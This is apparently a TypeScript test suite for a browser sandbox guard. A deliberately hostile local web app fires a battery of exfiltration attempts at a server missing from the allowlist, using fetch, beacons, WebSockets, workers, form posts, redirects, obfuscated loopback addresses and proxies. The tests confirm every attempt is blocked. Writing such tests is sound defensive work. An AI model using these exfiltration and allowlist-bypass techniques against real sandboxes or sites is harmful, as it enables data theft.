// M3.3a GUARD (tester): a hostile local app tries every way to reach a server that is NOT in run.json.
// Spec ids: M3.3-2 (guard: no proxy, host-resolver rule, route allowlist, WebSocket allowlist, dialogs, popups, downloads),
// M3-1, E43 (a click navigates off-origin), E50 (second allowed origin), A-M3-24 is in driver.test.ts.
// Local runs on a root container need ATLAS_NO_SANDBOX=1 and (when the browser revision differs) ATLAS_CHROMIUM_PATH. CI sets neither;
// nothing here sets or reads them: launchGuardedBrowser/observeApp read the env themselves.
import { readdir, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { observeApp } from '../src/index.ts';
import { launchGuardedBrowser } from '../src/test-only.ts';
import type { ObserveResult } from '../src/index.ts';
import {
  IS_WINDOWS,
  isAlive,
  trackBrowsers,
  cleanupAfterAll,
  countingProxy,
  countingServer,
  findOnDisk,
  freePort,
  makeProject,
  readLines,
  tmp,
  waitFor,
  withEnv,
} from './helpers.ts';
import type { Counting } from './helpers.ts';

cleanupAfterAll();
// needles are built at run time so this file (and the app source in the copy) never contains the whole string
const NAME = ['atlas', 'dl', 'canary'].join('-');
const BYTES = ['CANARY', 'DOWNLOAD', 'BYTES'].join('_');
const NAME2 = ['atlas', 'dl2', 'canary'].join('-');
const BYTES2 = ['CANARY', 'DOWNLOAD2', 'BYTES'].join('_');

// What the hostile page tries. Runs on load AND on click (`attack('load')`, `attack('click')`). Plain ES5 so it is one string.
// __E__ = the second server (NOT in run.json), __B__ = its port, __C__ = a second ALLOWED port (declared in run.json).
const BATTERY = `
function attack(tag) {
  var E = '__E__'; var q = '?secret=CANARY_QUERY_' + tag;
  function t(f) { try { f(); } catch (e) {} }
  function img(u) { t(function () { var i = new Image(); i.onerror = function () {}; i.src = u; }); }
  function f(u) { t(function () { fetch(u, { mode: 'no-cors' }).catch(function () {}); }); }
  function el(name, attrs, parent) { var n = document.createElement(name); for (var k in attrs) n.setAttribute(k, attrs[k]); (parent || document.head).appendChild(n); return n; }
  img(E + '/img' + q);
  t(function () { el('script', { src: E + '/s.js' + q }); });
  t(function () { el('link', { rel: 'stylesheet', href: E + '/c.css' + q }); });
  t(function () { var s = el('style', {}); s.textContent = '@import url("' + E + '/imp.css' + q + '"); body { background-image: url("' + E + '/bg' + q + '"); }'; });
  ['preconnect', 'dns-prefetch', 'prefetch', 'preload'].forEach(function (rel) {
    t(function () { el('link', { rel: rel, href: E + '/hint-' + rel + q, as: 'fetch' }); });
    t(function () { el('link', { rel: rel, href: 'http://localhost:__B__/hint-' + rel + q, as: 'fetch' }); });
    t(function () { el('link', { rel: rel, href: 'http://example.invalid/hint-' + rel + q, as: 'fetch' }); });
  });
  f(E + '/fetch' + q);
  t(function () { var x = new XMLHttpRequest(); x.open('GET', E + '/xhr' + q); x.onerror = function () {}; x.send(); });
  t(function () { navigator.sendBeacon(E + '/beacon' + q, 'CANARY_BODY'); });
  t(function () { var w = new WebSocket('ws://127.0.0.1:__B__/ws' + q); w.onerror = function () {}; });
  t(function () { var s = new EventSource(E + '/es' + q); s.onerror = function () {}; });
  t(function () { el('iframe', { src: E + '/iframe' + q }, document.body); });
  t(function () { el('iframe', { src: '/frame' }, document.body); });
  t(function () {
    el('iframe', { name: 'f' + tag, style: 'display:none' }, document.body);
    var form = el('form', { method: 'POST', action: E + '/form' + q, target: 'f' + tag, style: 'display:none' }, document.body);
    el('input', { type: 'hidden', name: 'x', value: 'CANARY_BODY' }, form);
    form.submit();
  });
  t(function () { navigator.serviceWorker.register('/sw.js').catch(function () {}); });
  t(function () { new Worker(E + '/w.js'); });
  t(function () { new Worker('/worker.js'); });
  t(function () { var b = new Blob(['try { importScripts("' + E + '/imp.js"); } catch (e) {} try { fetch("' + E + '/inworker", {mode:"no-cors"}).catch(function(){}); } catch (e) {}'], { type: 'text/javascript' }); new Worker(URL.createObjectURL(b)); });
  ['http://example.invalid/', 'https://example.invalid/', 'http://localhost:__B__/', 'http://[::1]:__B__/', 'http://2130706433:__B__/',
   'http://0x7f000001:__B__/', 'http://017700000001:__B__/', 'http://127.1:__B__/', 'http://127.0.0.1.nip.io:__B__/'].forEach(function (u) {
    img(u + 'n' + q); f(u + 'f' + q);
    t(function () { var x = new XMLHttpRequest(); x.open('GET', u + 'x' + q); x.onerror = function () {}; x.send(); });
  });
  // allowed on purpose: data:, blob:, the second allowed port, the app itself
  t(function () { fetch('data:text/plain,hello').then(function (r) { return r.text(); }).then(function (v) { return fetch('/mark/data-' + v + '-' + tag); }).catch(function () {}); });
  t(function () { var u = URL.createObjectURL(new Blob(['hi'])); fetch(u).then(function (r) { return r.text(); }).then(function (v) { return fetch('/mark/blob-' + v + '-' + tag); }).catch(function () {}); });
  t(function () { fetch('http://127.0.0.1:__C__/ok-cross').then(function (r) { return fetch('/mark/second-port-' + r.status + '-' + tag); }).catch(function () { fetch('/mark/second-port-failed-' + tag).catch(function () {}); }); });
}
`;

function hostileApp(opts: { E: string; B: number; C: number; logFile: string }): string {
  const battery = BATTERY.replace(/__E__/g, opts.E).replace(/__B__/g, String(opts.B)).replace(/__C__/g, String(opts.C));
  return `
const http = require('node:http');
const fs = require('node:fs');
const LOG = ${JSON.stringify(opts.logFile)};
const log = (l) => { try { fs.appendFileSync(LOG, l + '\\n'); } catch (e) {} };
const E = ${JSON.stringify(opts.E)};
const BATTERY = ${JSON.stringify(battery)};
const PAGE = '<!doctype html><html><head><title>hostile</title></head><body>'
  + '<button id="b1" onclick="attack(\\'click\\')">attack</button>'
  + '<button onclick="window.open(\\'' + E + '/pop1\\')">pop1</button>'
  + '<button onclick="window.open(\\'/popup-ok\\')">pop2</button>'
  + '<button onclick="var a=document.createElement(\\'a\\'); a.target=\\'_blank\\'; a.href=\\'' + E + '/pop3\\'; document.body.appendChild(a); a.click()">pop3</button>'
  + '<button onclick="location.href=\\'/dl\\'">download</button>'
  + '<button onclick="alert(\\'a\\'); var c = confirm(\\'c\\'); var p = prompt(\\'p\\'); window.onbeforeunload = function () { return \\'x\\'; }; fetch(\\'/mark/dialogs-done\\')">dialogs</button>'
  + '<button onclick="fetch(\\'/mark/after-dialogs\\')">after</button>'
  + '<a href="' + E + '/link">second server link</a><a href="http://example.invalid/">invalid link</a>'
  + '<a href="javascript:void(0)">js</a><a href="mailto:a@b.invalid">mail</a>'
  + '<button onclick="location.href=\\'' + E + '/leave\\'">leave</button>'
  + '<script src="/attack.js"></script><script>alert("on load"); attack("load");</script></body></html>';
http.createServer((q, r) => {
  const u = new URL(q.url, 'http://x');
  log('A ' + q.method + ' ' + u.pathname);
  const send = (type, body) => { r.setHeader('content-type', type); r.end(body); };
  if (u.pathname === '/attack.js') return send('text/javascript', BATTERY);
  if (u.pathname === '/redir') { r.statusCode = 302; r.setHeader('location', E + '/redirect-target?x=CANARY_REDIR'); return r.end(); }
  if (u.pathname === '/sw.js') return send('text/javascript', 'self.addEventListener("fetch", () => {});');
  if (u.pathname === '/worker.js') return send('text/javascript', 'fetch("' + E + '/from-worker", { mode: "no-cors" }).catch(() => {});');
  if (u.pathname === '/dl') { r.setHeader('content-disposition', 'attachment; filename="atlas-dl-' + 'canary.bin"'); return send('application/octet-stream', 'CANARY_DOWNLOAD_' + 'BYTES'); }
  if (u.pathname === '/popup-ok') return send('text/html', '<html><body>popup</body></html>');
  if (u.pathname === '/frame') return send('text/html', '<script>setTimeout(function () { location.href = "' + E + '/frame-nav"; }, 20);</script>');
  if (u.pathname === '/mark' || u.pathname.startsWith('/mark/')) return send('text/plain', 'ok');
  send('text/html', PAGE);
}).listen(Number(process.env.PORT), process.env.HOST);
`;
}

const APP_C = `
const http = require('node:http');
http.createServer((q, r) => { r.setHeader('access-control-allow-origin', '*'); r.end('cross-ok'); }).listen(Number(process.env.PORT), process.env.HOST);
`;

describe('GUARD: a hostile app cannot reach a server that is not in run.json (M3.3-2, M3-1, E43)', () => {
  let r: ObserveResult;
  let second: Counting;
  let proxy: Counting;
  let evil: string;
  let logFile: string;
  let rootDir: string;
  let mineBrowsers: number[] = [];
  let ms = 0;

  beforeAll(async () => {
    second = await countingServer();
    proxy = await countingProxy();
    const web = await freePort();
    const api = await freePort();
    evil = `http://127.0.0.1:${second.port}`;
    logFile = join(await tmp(), 'a.log');
    await writeFile(logFile, '');
    rootDir = await makeProject({
      processes: [
        { name: 'web', port: web, code: hostileApp({ E: evil, B: second.port, C: api, logFile }) },
        { name: 'api', port: api, cwd: 'api', code: APP_C },
      ],
    });
    const px = `http://127.0.0.1:${proxy.port}`;
    // the proxy env vars point at the counting proxy; no_proxy is cleared so Chromium has no reason to skip it
    const tracker = IS_WINDOWS ? { stop: () => [] as number[] } : trackBrowsers();
    const t0 = Date.now();
    r = await withEnv(
      { http_proxy: px, HTTP_PROXY: px, https_proxy: px, HTTPS_PROXY: px, all_proxy: px, ALL_PROXY: px, no_proxy: undefined, NO_PROXY: undefined },
      () => observeApp({ rootDir, trust: true }),
    );
    ms = Date.now() - t0;
    // the browser is closed when observeApp returns; wait until it is really gone, then every count is final
    mineBrowsers = tracker.stop();
    const gone = await waitFor(() => (mineBrowsers.filter((p) => isAlive(p)).length === 0 ? true : undefined), 15_000, 100);
    expect(gone, `browser processes still running after observeApp: ${mineBrowsers.filter((p) => isAlive(p)).join(',')}`).toBe(true);
  }, 180_000);

  afterAll(async () => {
    await second?.close();
    await proxy?.close();
  });

  it('M3.3-2: the second server (not in run.json) saw ZERO connections, requests and upgrades', () => {
    expect(second.log, `second server saw: ${second.log.join(' | ')}`).toEqual([]);
    expect(second.hits()).toBe(0);
  });

  it('M3.3-2: a proxy from http_proxy/https_proxy (--no-proxy-server) got ZERO connections', () => {
    expect(proxy.log, `proxy saw: ${proxy.log.join(' | ')}`).toEqual([]);
    expect(proxy.hits()).toBe(0);
  });

  it('M3.3-2: one net.blocked per distinct origin; origins only (no path, no query, no user info), and no duplicates', () => {
    const blocked = r.diagnostics.filter((d) => d.code === 'net.blocked');
    const origins = blocked.map((d) => String(d.args[0]));
    expect(new Set(origins).size, `duplicates in ${origins.join(', ')}`).toBe(origins.length);
    for (const d of blocked) {
      expect(d.severity).toBe('info');
      expect(d.args).toHaveLength(1);
      expect(String(d.args[0])).toMatch(/^(https?|wss?):\/\/[^/?#@\s]+$/); // scheme + host(+port) only
    }
    const B = second.port;
    // every origin the page tried (Chromium writes every numeric form of 127.0.0.1 the same way)
    for (const want of [evil, `ws://127.0.0.1:${B}`, 'http://example.invalid', 'https://example.invalid', `http://localhost:${B}`, `http://[::1]:${B}`, `http://127.0.0.1.nip.io:${B}`]) {
      expect(origins, `blocked origins: ${origins.join(', ')}`).toContain(want);
    }
    // nothing is reported that the page did not try, and the allowed things are never "blocked"
    const allowedPorts = r.plan.processes.map((p) => p.port);
    for (const o of origins) {
      expect(o).not.toMatch(/^(data|blob|about):/);
      for (const p of allowedPorts) expect(o).not.toBe(`http://127.0.0.1:${p}`);
    }
    expect(origins.every((o) => o.includes(String(B)) || o.includes('example.invalid')), origins.join(', ')).toBe(true);
  });

  it('M3.3-2: no query or body canary appears anywhere in the result', () => {
    const json = JSON.stringify({ o: r.observations, d: r.diagnostics, s: r.spans, t: r.truncated });
    for (const canary of ['CANARY_QUERY', 'CANARY_BODY', 'CANARY_REDIR', 'CANARY_DOWNLOAD_BYTES']) expect(json, canary).not.toContain(canary);
  });

  it('M3.3-2: data: and blob: URLs work (the app got their answers); the second ALLOWED port works and is not "blocked" (E50)', async () => {
    const marks = await waitFor(() => {
      const l = readLines(logFile).filter((x) => x.startsWith('A GET /mark/'));
      return l.length > 0 ? l : undefined;
    }, 5_000);
    const text = (marks ?? []).join('\n');
    for (const want of ['/mark/data-hello-load', '/mark/data-hello-click', '/mark/blob-hi-load', '/mark/blob-hi-click', '/mark/second-port-200-load', '/mark/second-port-200-click']) {
      expect(text, `marks seen:\n${text}`).toContain(want);
    }
    expect(text).not.toContain('second-port-failed');
  });

  it('M3.3-2: the page was driven: attack (click), the popups, dialogs and the download ran, and the loop went on after the dialogs', () => {
    const labels = r.observations.map((o) => o.action.label);
    for (const want of ['attack', 'pop1', 'pop2', 'pop3', 'download', 'dialogs', 'after']) expect(labels, labels.join(',')).toContain(want);
    // alert/confirm/prompt/beforeunload never hang: `after` (the next candidate) was reached and its request was made
    expect(readLines(logFile)).toEqual(expect.arrayContaining(['A GET /mark/dialogs-done', 'A GET /mark/after-dialogs']));
    expect(r.diagnostics.filter((d) => d.severity === 'error')).toEqual([]);
    // the whole thing is bounded (a dialog that hangs would sit until the 60 s total)
    expect(ms, `observeApp took ${ms} ms`).toBeLessThan(60_000);
  });

  it('M3.3-2: popups are closed and counted: one popup.blocked with the number of popups (3 buttons, 3 popups)', () => {
    const p = r.diagnostics.filter((d) => d.code === 'popup.blocked');
    expect(p).toHaveLength(1);
    expect(p[0]?.severity).toBe('info');
    expect(p[0]?.args).toEqual([3]);
  });

  it('M3.3-2: the download was requested (the app saw it) and nothing landed on disk', async () => {
    expect(readLines(logFile)).toContain('A GET /dl');
    // the browser is closed: its temp artifacts are gone; the bytes must not be anywhere in the temp folder or the project
    expect(await findOnDisk(tmpdir(), NAME, 2)).toEqual([]);
    expect(await findOnDisk(tmpdir(), BYTES, 2)).toEqual([]);
    expect(await findOnDisk(process.cwd(), NAME, 2)).toEqual([]);
    expect(await findOnDisk(rootDir, NAME, 5)).toEqual([]);
  });

  it('M3.3-2: no browser process is left (this run)', () => {
    if (IS_WINDOWS) return; // ps is POSIX; the A-13 gap (no process-tree proof on Windows) stays, said in 03-tests.md
    expect(mineBrowsers.length, 'the tracker saw no browser process: the check proves nothing').toBeGreaterThan(0);
    expect(mineBrowsers.filter((p) => isAlive(p))).toEqual([]);
  });

  it('M3.3-2: the sandbox flag is reported (true unless the env switch for root containers is on)', () => {
    expect(r.browserSandbox).toBe(process.env['ATLAS_NO_SANDBOX'] !== '1');
  });
});

// A redirect from the app (allowed origin) to a server that is NOT in run.json. Playwright runs the route handler for the
// first request only; Chromium follows the redirect inside the network stack. Found by the tester (03-tests.md, bug G-1), fixed by the
// per-hop CDP guard (A-M3-28). More ways to leak (workers, popups, speculation rules, WebRTC) are in guard-probes.test.ts.
function redirectApp(E: string): string {
  return `
const http = require('node:http');
const E = ${JSON.stringify(E)};
const PAGE = '<!doctype html><html><body>'
  + '<img src="/redir?img"><script src="/redir?script"></script><iframe src="/redir?iframe"></iframe>'
  + '<a href="/redir-nav">go</a>'
  + '<script>fetch("/redir?fetch", { mode: "no-cors" }).catch(function () {}); fetch("/redir307", { method: "POST", body: "CANARY_BODY", mode: "no-cors" }).catch(function () {});</script>'
  + '</body></html>';
http.createServer((q, r) => {
  const u = new URL(q.url, 'http://x');
  if (u.pathname === '/redir') { r.statusCode = 302; r.setHeader('location', E + '/redirect-target?x=CANARY_REDIR'); return r.end(); }
  if (u.pathname === '/redir307') { r.statusCode = 307; r.setHeader('location', E + '/redirect-307'); return r.end(); }
  if (u.pathname === '/redir-nav') { r.statusCode = 302; r.setHeader('location', E + '/redirect-nav'); return r.end(); }
  r.setHeader('content-type', 'text/html');
  r.end(PAGE);
}).listen(Number(process.env.PORT), process.env.HOST);
`;
}

describe('GUARD: a redirect from the app to a non-run.json server (M3.3-2, E43)', () => {
  let r: ObserveResult;
  let second: Counting;

  beforeAll(async () => {
    second = await countingServer();
    const web = await freePort();
    const root = await makeProject({ processes: [{ name: 'web', port: web, code: redirectApp(`http://127.0.0.1:${second.port}`) }] });
    r = await observeApp({ rootDir: root, trust: true });
  }, 120_000);
  afterAll(async () => {
    await second?.close();
  });

  it('E43 (control): the redirect attempts really ran (the page was driven, the link was clicked) and the run ended cleanly', () => {
    expect(r.observations.map((o) => o.action.label)).toContain('go');
    expect(r.diagnostics.filter((d) => d.severity === 'error')).toEqual([]);
  });

  // G-1 (High, fixed in b0a9dc2): the guard used to check only the FIRST request. A 302/307 from an allowed origin to any other 127.0.0.1 port
  // was followed by Chromium without a second route call, so the second server got the GET (and the 307 POST with its body).
  it('G-1: a 302/307 from the app to a server not in run.json must reach it ZERO times (M3.3-2)', () => {
    expect(second.log, `second server saw: ${second.log.join(' | ')}`).toEqual([]);
  });
});

// Each layer on its own. The route allowlist is the layer that stops a numeric 127.0.0.1:<other port>; the two Chromium launch args are the
// layers that must hold EVEN IF a request gets past the route (a hint, a bug, a new request type). So these tests remove the route
// (`unrouteAll`) and check what Chromium alone does.
const PROXY_VARS = ['http_proxy', 'HTTP_PROXY', 'https_proxy', 'HTTPS_PROXY', 'all_proxy', 'ALL_PROXY', 'no_proxy', 'NO_PROXY'];
const noProxyEnv = Object.fromEntries(PROXY_VARS.map((k) => [k, undefined])) as Record<string, undefined>;

/** A page on an allowed port; the route is removed after the first load, so ONLY Chromium's own layers are left. */
async function withoutRoute<T>(env: Record<string, string | undefined>, body: (page: import('playwright-core').Page, B: number) => Promise<T>, second: Counting): Promise<T> {
  const { createServer } = await import('node:http');
  const port = await freePort();
  const srv = createServer((_q, res) => {
    res.setHeader('content-type', 'text/html');
    res.end('<html><body>ok</body></html>');
  });
  await new Promise<void>((ok) => srv.listen(port, '127.0.0.1', ok));
  try {
    return await withEnv(env, async () => {
      const g = await launchGuardedBrowser({ ports: [port] });
      try {
        await g.page.goto(`http://127.0.0.1:${port}/`);
        await g.context.unrouteAll({ behavior: 'wait' }); // from now on only Chromium's own layers stop a request
        return await body(g.page, second.port);
      } finally {
        await g.close();
      }
    });
  } finally {
    await new Promise<void>((ok) => srv.close(() => ok()));
  }
}

describe('GUARD: the launch args hold without the route (M3.3-2: --host-resolver-rules, --no-proxy-server)', () => {
  it('M3.3-2 (--host-resolver-rules): without the route, no name resolves (localhost, foo.localhost, nip.io, example.invalid); the numeric 127.0.0.1:B is refused by the CDP hop guard (A-M3-36)', async () => {
    const second = await countingServer();
    try {
      const results = await withoutRoute(
        noProxyEnv,
        async (page, B) =>
          (await page.evaluate(`(async () => {
            const urls = ['http://127.0.0.1:${B}/numeric', 'http://localhost:${B}/localhost', 'http://127.0.0.1.nip.io:${B}/nip', 'http://example.invalid/invalid', 'https://example.invalid/invalid-tls', 'http://foo.localhost:${B}/foo-localhost'];
            // allSettled: the condition is "every request has finished (an answer or an error)"
            const out = await Promise.allSettled(urls.map((u) => fetch(u, { mode: 'no-cors' })));
            return out.map((o, i) => [urls[i], o.status]);
          })()`)) as [string, string][],
        second,
      );
      expect(results).toHaveLength(6);
      const byPath = Object.fromEntries(results.map(([u, st]) => [new URL(u).pathname, st]));
      // A-M3-36: Chromium's own rule does not stop the numeric loopback address (EXCLUDE 127.0.0.1), but since A-M3-32(a) the CDP hop guard
      // (a second layer next to the removed route) refuses it. The host-resolver rule is checked on its own by the NAME lookups below.
      expect(byPath['/numeric'], 'the numeric request is refused by the hop guard even without the route').toBe('rejected');
      for (const name of ['/localhost', '/nip', '/invalid', '/invalid-tls', '/foo-localhost']) expect(byPath[name], name).toBe('rejected');
      // the second server saw NOTHING: the numeric request was refused and no name was resolved to it
      const paths = second.log.filter((l) => l.startsWith('request ')).map((l) => l.split(' ')[2]);
      expect(paths, `second server saw: ${second.log.join(' | ')}`).toEqual([]);
    } finally {
      await second.close();
    }
  }, 120_000);

  // G-2 (Low, defence in depth, fixed in b0a9dc2): `--no-proxy-server` alone did NOT stop Chromium 1243 (headless shell) from using the proxy of the
  // http_proxy/https_proxy env vars (proved with a bare Playwright launch: example.invalid still went to the proxy as `GET http://...` and
  // `CONNECT ...:443`); `--proxy-server=direct://` keeps the proxy at zero. The route layer stopped every request anyway.
  it('G-2: without the route, a proxy from the env still gets ZERO connections (--no-proxy-server must really switch the proxy off)', async () => {
    const second = await countingServer();
    const proxy = await countingProxy();
    const px = `http://127.0.0.1:${proxy.port}`;
    try {
      await withoutRoute(
        { ...noProxyEnv, http_proxy: px, HTTP_PROXY: px, https_proxy: px, HTTPS_PROXY: px },
        (page) => page.evaluate(`Promise.allSettled([fetch('http://example.invalid/a', { mode: 'no-cors' }), fetch('https://example.invalid/b', { mode: 'no-cors' })])`),
        second,
      );
      expect(proxy.log, `proxy saw: ${proxy.log.join(' | ')}`).toEqual([]);
    } finally {
      await second.close();
      await proxy.close();
    }
  }, 120_000);

  it('M3.3-2: the route alone also stops the numeric address: a page that asks for another 127.0.0.1 port gets an error and the server sees nothing', async () => {
    const { createServer } = await import('node:http');
    const second = await countingServer();
    const port = await freePort();
    const srv = createServer((_q, res) => {
      res.setHeader('content-type', 'text/html');
      res.end('<html><body>ok</body></html>');
    });
    await new Promise<void>((ok) => srv.listen(port, '127.0.0.1', ok));
    const g = await launchGuardedBrowser({ ports: [port] });
    try {
      await g.page.goto(`http://127.0.0.1:${port}/`);
      const st = await g.page.evaluate(`(async () => { const o = await Promise.allSettled([fetch('http://127.0.0.1:${second.port}/numeric', { mode: 'no-cors' })]); return o[0].status; })()`);
      expect(st).toBe('rejected');
      expect(g.diagnostics().filter((d) => d.code === 'net.blocked').map((d) => d.args)).toEqual([[`http://127.0.0.1:${second.port}`]]);
      expect(second.log).toEqual([]);
    } finally {
      await g.close();
      await new Promise<void>((ok) => srv.close(() => ok()));
      await second.close();
    }
  }, 120_000);
});

describe('GUARD: the download is cancelled and a dialog does not hang (launchGuardedBrowser directly)', () => {
  it('M3.3-2: acceptDownloads false: after a real attachment download, no Playwright artifact file exists', async () => {
    const A = await countingServer(); // used as the allowed origin; answers 200 'x' for everything
    await A.close();
    const port = await freePort();
    const { createServer } = await import('node:http');
    const served: string[] = [];
    const srv = createServer((q, res) => {
      served.push(q.url ?? '');
      if (q.url === '/dl') {
        res.setHeader('content-disposition', `attachment; filename="atlas-dl2-${'canary'}.bin"`);
        res.setHeader('content-type', 'application/octet-stream');
        res.end(`CANARY_DOWNLOAD2_${'BYTES'}`);
        return;
      }
      res.setHeader('content-type', 'text/html');
      res.end('<html><body>page</body></html>');
    });
    await new Promise<void>((ok) => srv.listen(port, '127.0.0.1', ok));
    const g = await launchGuardedBrowser({ ports: [port] });
    try {
      await g.page.goto(`http://127.0.0.1:${port}/`);
      await g.page.evaluate("(() => { location.href = '/dl'; })()");
      const got = await waitFor(() => (served.includes('/dl') ? true : undefined), 15_000);
      expect(got, `server saw ${served.join(',')}`).toBe(true);
      // the download pipeline has run when the request is served AND Playwright has had the event: wait on a condition we can see
      // (the page is still the original page: a download does not navigate)
      await waitFor(async () => ((await g.page.evaluate('document.readyState')) === 'complete' ? true : undefined), 5_000);
      expect(g.page.url()).toBe(`http://127.0.0.1:${port}/`);
      // nothing with the name or the bytes may be anywhere while the browser is still open (that is where artifacts live)
      expect(await findOnDisk(tmpdir(), NAME2, 3)).toEqual([]);
      expect(await findOnDisk(tmpdir(), BYTES2, 3)).toEqual([]);
      const artifacts = (await readdir(tmpdir())).filter((n) => n.startsWith('playwright-artifacts-'));
      for (const a of artifacts) expect(await readdir(join(tmpdir(), a)), `artifact folder ${a}`).toEqual([]);
    } finally {
      await g.close();
      await new Promise<void>((ok) => srv.close(() => ok()));
    }
  }, 120_000);

  it('M3.3-2: popups (window.open, a user click) are CLOSED and counted: only the main page is left, popup.blocked has the count', async () => {
    const port = await freePort();
    const { createServer } = await import('node:http');
    const srv = createServer((q, res) => {
      res.setHeader('content-type', 'text/html');
      res.end(q.url === '/popup-ok' ? '<html><body>popup</body></html>' : `<html><body><button onclick="window.open('/popup-ok')">open</button></body></html>`);
    });
    await new Promise<void>((ok) => srv.listen(port, '127.0.0.1', ok));
    const g = await launchGuardedBrowser({ ports: [port] });
    try {
      await g.page.goto(`http://127.0.0.1:${port}/`);
      await g.page.click('button'); // a real click = a user gesture, so Chromium lets the popup open
      // condition: the popup was seen (counted) AND it is gone again
      const settled = await waitFor(() => {
        const counted = g.diagnostics().find((d) => d.code === 'popup.blocked')?.args[0] === 1;
        return counted && g.context.pages().length === 1 ? true : undefined;
      }, 15_000, 50);
      expect(settled, `pages open: ${g.context.pages().length}; diagnostics: ${JSON.stringify(g.diagnostics())}`).toBe(true);
      expect(g.context.pages()[0]).toBe(g.page);
    } finally {
      await g.close();
      await new Promise<void>((ok) => srv.close(() => ok()));
    }
  }, 120_000);

  it('M3.3-2: alert, confirm, prompt and beforeunload are dismissed; the page keeps working', async () => {
    const port = await freePort();
    const { createServer } = await import('node:http');
    const srv = createServer((_q, res) => {
      res.setHeader('content-type', 'text/html');
      res.end('<html><body><script>window.onbeforeunload = function () { return "x"; };</script>ok</body></html>');
    });
    await new Promise<void>((ok) => srv.listen(port, '127.0.0.1', ok));
    const g = await launchGuardedBrowser({ ports: [port] });
    try {
      await g.page.goto(`http://127.0.0.1:${port}/`);
      // each call would block forever without a dialog handler; dismissed they return false/null
      const out = await g.page.evaluate("(() => [typeof alert('a'), confirm('c'), prompt('p')])()");
      expect(out).toEqual(['undefined', false, null]);
      // a beforeunload dialog (if Chromium raises one here) is dismissed = "stay": goto may fail with ERR_ABORTED, it must not hang
      await g.page.goto(`http://127.0.0.1:${port}/?again`, { timeout: 15_000 }).catch(() => undefined);
      expect(await g.page.evaluate('1 + 1')).toBe(2);
    } finally {
      await g.close();
      await new Promise<void>((ok) => srv.close(() => ok()));
    }
  }, 120_000);

  it('M3.3-2: the context is locked down: service workers blocked, no permissions, en-US, UTC, fixed viewport', async () => {
    const port = await freePort();
    const { createServer } = await import('node:http');
    const srv = createServer((q, res) => {
      if (q.url === '/sw.js') {
        res.setHeader('content-type', 'text/javascript');
        res.end('self.addEventListener("fetch", () => {});');
        return;
      }
      res.setHeader('content-type', 'text/html');
      res.end('<html><body>ok</body></html>');
    });
    await new Promise<void>((ok) => srv.listen(port, '127.0.0.1', ok));
    const g = await launchGuardedBrowser({ ports: [port] });
    try {
      await g.page.goto(`http://127.0.0.1:${port}/`);
      const info = await g.page.evaluate(`(async () => {
        try { await navigator.serviceWorker.register('/sw.js'); } catch (e) {}
        const regs = (await navigator.serviceWorker.getRegistrations()).length;
        const sw = regs === 0 && navigator.serviceWorker.controller === null ? 'none' : 'active';
        const geo = await new Promise((ok) => navigator.geolocation.getCurrentPosition(() => ok('granted'), () => ok('denied'), { timeout: 3000 }));
        const perm = (await navigator.permissions.query({ name: 'notifications' })).state;
        return { sw, geo, perm, lang: navigator.language, tz: Intl.DateTimeFormat().resolvedOptions().timeZone, w: innerWidth, h: innerHeight, cookies: document.cookie, ls: localStorage.length };
      })()`);
      expect(info).toMatchObject({ sw: 'none', geo: 'denied', lang: 'en-US', tz: 'UTC', w: 1280, h: 800, cookies: '', ls: 0 });
      expect((info as { perm: string }).perm).not.toBe('granted');
    } finally {
      await g.close();
      await new Promise<void>((ok) => srv.close(() => ok()));
    }
  }, 120_000);
});
